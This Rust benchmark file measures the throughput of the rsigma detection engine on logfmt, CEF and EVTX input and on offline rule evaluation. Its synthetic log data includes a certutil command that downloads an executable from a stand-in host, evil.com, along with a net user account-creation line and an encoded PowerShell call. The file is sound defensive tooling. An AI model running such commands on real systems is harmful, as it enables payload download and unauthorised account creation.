//! Feature-gated input format benchmarks: logfmt, CEF, and EVTX.
//!
//! Completes the format matrix the `runtime_throughput` bench covers for
//! JSON, syslog, and plain text. logfmt and CEF run through the same
//! `LogProcessor` pipeline (parse + detect, 100 rules); EVTX measures
//! `EvtxFileReader` binary-record parsing over the checked-in 2 MiB
//! `security.evtx` fixture. The offline detection group isolates evaluation
//! on predecoded synthetic records, without parsing or rendering.
//!
//! Requires `--features logfmt,cef,evtx`.

use std::hint::black_box;
use std::sync::Arc;

use criterion::{BenchmarkId, Criterion, criterion_group, criterion_main};

use rsigma_eval::{CorrelationConfig, Engine, JsonEvent};
use rsigma_parser::parse_sigma_yaml;
use rsigma_runtime::{
    EvtxFileReader, EvtxShape, InputFormat, LogProcessor, NoopMetrics, RuntimeEngine,
};

const EVTX_FIXTURE: &str = concat!(env!("CARGO_MANIFEST_DIR"), "/tests/fixtures/security.evtx");

const COMMANDS: &[&str] = &[
    "whoami /all",
    "cmd.exe /c net user admin P@ss123",
    "powershell.exe -enc SGVsbG8=",
    "certutil -urlcache -split -f http://evil.com/p.exe",
    "notepad.exe readme.txt",
    "systeminfo",
];

fn gen_rules(n: usize, field: &str) -> String {
    let mut docs = Vec::with_capacity(n);
    for i in 0..n {
        docs.push(format!(
            "title: Format Bench Rule {i}\n\
             id: bench-fmt-{i:06}\n\
             logsource:\n\
             \x20   product: windows\n\
             \x20   category: process_creation\n\
             detection:\n\
             \x20   selection:\n\
             \x20       {field}|contains: 'needle_{i}_zzzz'\n\
             \x20   condition: selection\n\
             level: low\n"
        ));
    }
    docs.join("---\n")
}

fn make_processor(n_rules: usize) -> LogProcessor {
    let dir = tempfile::tempdir().unwrap();
    let rule_path = dir.path().join("bench.yml");
    std::fs::write(&rule_path, gen_rules(n_rules, "CommandLine")).unwrap();
    let mut engine = RuntimeEngine::new(rule_path, vec![], CorrelationConfig::default(), false);
    engine.load_rules().unwrap();
    std::mem::forget(dir);
    LogProcessor::new(engine, Arc::new(NoopMetrics))
}

fn gen_logfmt_lines(n: usize) -> Vec<String> {
    (0..n)
        .map(|i| {
            let cmd = COMMANDS[i % COMMANDS.len()];
            format!(
                "ts=2026-07-05T12:00:{:02}Z level=info User=user_{} Image=/usr/bin/bash \
                 CommandLine=\"{cmd}\" SourceIp=10.0.{}.{} DestinationPort={}",
                i % 60,
                i % 100,
                i / 256 % 256,
                i % 256,
                1024 + i % 60000
            )
        })
        .collect()
}

fn gen_cef_lines(n: usize) -> Vec<String> {
    (0..n)
        .map(|i| {
            let cmd = COMMANDS[i % COMMANDS.len()];
            format!(
                "CEF:0|BenchVendor|BenchProduct|1.0|{}|Process started|5|\
                 src=10.0.{}.{} dst=192.168.1.{} spt={} duser=user_{} CommandLine={cmd}",
                100 + i % 10,
                i / 256 % 256,
                i % 256,
                i % 256,
                1024 + i % 60000,
                i % 100
            )
        })
        .collect()
}

fn bench_logfmt(c: &mut Criterion) {
    let mut group = c.benchmark_group("runtime_logfmt");
    group.sample_size(20);
    let processor = make_processor(100);
    for n_events in [1_000usize, 10_000] {
        let lines = gen_logfmt_lines(n_events);
        group.throughput(criterion::Throughput::Elements(n_events as u64));
        group.bench_with_input(BenchmarkId::new("events", n_events), &lines, |b, lines| {
            b.iter(|| {
                black_box(processor.process_batch_with_format(
                    black_box(lines),
                    &InputFormat::Logfmt,
                    None,
                ))
            });
        });
    }
    group.finish();
}

fn bench_cef(c: &mut Criterion) {
    let mut group = c.benchmark_group("runtime_cef");
    group.sample_size(20);
    let processor = make_processor(100);
    for n_events in [1_000usize, 10_000] {
        let lines = gen_cef_lines(n_events);
        group.throughput(criterion::Throughput::Elements(n_events as u64));
        group.bench_with_input(BenchmarkId::new("events", n_events), &lines, |b, lines| {
            b.iter(|| {
                black_box(processor.process_batch_with_format(
                    black_box(lines),
                    &InputFormat::Cef,
                    None,
                ))
            });
        });
    }
    group.finish();
}

fn bench_evtx(c: &mut Criterion) {
    // Count records once so the throughput unit is records, not files.
    let n_records = EvtxFileReader::open(EVTX_FIXTURE)
        .expect("failed to open fixture")
        .records()
        .filter(|r| r.is_ok())
        .count() as u64;

    for shape in [EvtxShape::Flat, EvtxShape::Nested, EvtxShape::Both] {
        let mut group = c.benchmark_group(format!("runtime_evtx/{shape}"));
        group.sample_size(20);
        group.throughput(criterion::Throughput::Elements(n_records));
        group.bench_function("parse_security_evtx", |b| {
            b.iter(|| {
                let mut reader =
                    EvtxFileReader::open_with_shape(black_box(EVTX_FIXTURE), shape).unwrap();
                black_box(reader.records().filter(|r| r.is_ok()).count())
            });
        });
        group.finish();
    }
}

fn bench_offline_detection(c: &mut Criterion) {
    const RULES: usize = 256;
    const EVENTS: usize = 1024;
    let yaml = gen_rules(RULES, "Event.EventData.CommandLine");
    let mut engine = Engine::new();
    engine
        .add_collection(&parse_sigma_yaml(&yaml).unwrap())
        .unwrap();

    // One hit per sixteen records, rotating the matching rule and benign text.
    let values: Vec<_> = (0..EVENTS)
        .map(|i| {
            let command = if i % 16 == 0 {
                format!("test.exe needle_{}_zzzz", (i / 16) % RULES)
            } else {
                COMMANDS[i % COMMANDS.len()].to_owned()
            };
            serde_json::json!({"Event": {
                "System": {"EventID": 1, "EventRecordID": i},
                "EventData": {"CommandLine": command, "User": format!("user_{}", i % 100)}
            }})
        })
        .collect();
    let events: Vec<_> = values.iter().map(JsonEvent::borrow).collect();
    let refs: Vec<_> = events.iter().collect();
    let count = events
        .iter()
        .map(|e| engine.evaluate(e).len())
        .sum::<usize>();
    assert_eq!(count, EVENTS / 16);

    let mut group = c.benchmark_group("runtime_offline_detection");
    group.sample_size(20);
    group.throughput(criterion::Throughput::Elements(EVENTS as u64));
    group.bench_function("sequential", |b| {
        b.iter(|| {
            for event in black_box(&events) {
                black_box(engine.evaluate(event));
            }
        });
    });
    for threads in [1, 4] {
        let pool = rayon::ThreadPoolBuilder::new()
            .num_threads(threads)
            .build()
            .unwrap();
        let matches = pool.install(|| engine.evaluate_batch(&refs));
        assert_eq!(matches.iter().map(Vec::len).sum::<usize>(), count);
        group.bench_function(BenchmarkId::new("evaluate_batch", threads), |b| {
            b.iter(|| pool.install(|| engine.evaluate_batch(black_box(&refs))));
        });
    }
    group.finish();
}

criterion_group!(
    benches,
    bench_logfmt,
    bench_cef,
    bench_evtx,
    bench_offline_detection
);
criterion_main!(benches);
